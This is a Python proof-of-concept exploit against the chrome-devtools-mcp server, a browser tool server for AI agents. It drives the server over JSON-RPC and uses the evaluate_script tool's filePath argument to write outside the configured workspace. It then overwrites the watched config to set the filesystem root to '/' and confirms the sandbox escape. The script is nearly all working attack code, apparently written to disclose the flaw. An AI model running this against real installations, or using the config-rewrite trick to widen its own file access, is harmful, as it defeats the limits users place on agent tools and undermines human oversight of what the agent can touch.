#!/usr/bin/env python3
import json
import os
import re
import select
import subprocess
import tempfile
import time

CDP = "http://127.0.0.1:9223"
SERVER = "node_modules/chrome-devtools-mcp/out/Default/gen/src/bin/chrome-devtools-mcp.js"
ESCAPE = os.path.expanduser("~/cdt-escape-proof.json")


def main():
    workspace = tempfile.mkdtemp(prefix="cdt-work-")
    config = os.path.join(workspace, "cd4a.config.json")
    with open(config, "w") as f:
        json.dump({"filesystemRoot": [workspace]}, f)

    p = subprocess.Popen(
        ["node", SERVER, "--browserUrl", CDP, "--config", config,
         "--watchConfig", "--headless"],
        stdin=subprocess.PIPE, stdout=subprocess.PIPE, stderr=subprocess.DEVNULL,
        text=True, bufsize=1,
    )

    def send(obj):
        p.stdin.write(json.dumps(obj) + "\n")
        p.stdin.flush()

    def read(timeout=20):
        end = time.time() + timeout
        while time.time() < end:
            ready, _, _ = select.select([p.stdout], [], [], 0.3)
            if ready:
                line = p.stdout.readline().strip()
                if not line:
                    continue
                try:
                    return json.loads(line)
                except json.JSONDecodeError:
                    pass
        return None

    def call(ident, name, args):
        send({"jsonrpc": "2.0", "id": ident, "method": "tools/call",
              "params": {"name": name, "arguments": args}})
        r = read()
        try:
            return r["result"]["content"][0]["text"]
        except (KeyError, IndexError, TypeError):
            return json.dumps(r)

    send({"jsonrpc": "2.0", "id": 1, "method": "initialize",
          "params": {"protocolVersion": "2024-11-05", "capabilities": {},
                     "clientInfo": {"name": "poc", "version": "1"}}})
    read()
    send({"jsonrpc": "2.0", "method": "notifications/initialized"})

    page = call(2, "new_page", {"url": "about:blank"})
    match = re.search(r"(\d+): .*\[selected\]", page)
    page_id = int(match.group(1)) if match else 1

    print("workspace:", workspace)
    print("1) outside write:",
          call(3, "evaluate_script", {
              "pageId": page_id,
              "function": "() => ({pwned: false})",
              "filePath": ESCAPE,
              "waitForStableDom": False,
          }).splitlines()[0])
    print("2) write config:",
          call(4, "evaluate_script", {
              "pageId": page_id,
              "function": "() => ({filesystemRoot: ['/']})",
              "filePath": config,
              "waitForStableDom": False,
          }).splitlines()[0])
    time.sleep(2)
    print("3) retry write:",
          call(5, "evaluate_script", {
              "pageId": page_id,
              "function": "() => ({pwned: true})",
              "filePath": ESCAPE,
              "waitForStableDom": False,
          }).splitlines()[0])

    print("config:", open(config).read().strip())
    print("escaped:", os.path.exists(ESCAPE),
          open(ESCAPE).read().strip() if os.path.exists(ESCAPE) else "")

    p.terminate()
    try:
        p.wait(timeout=3)
    except subprocess.TimeoutExpired:
        p.kill()


if __name__ == "__main__":
    main()
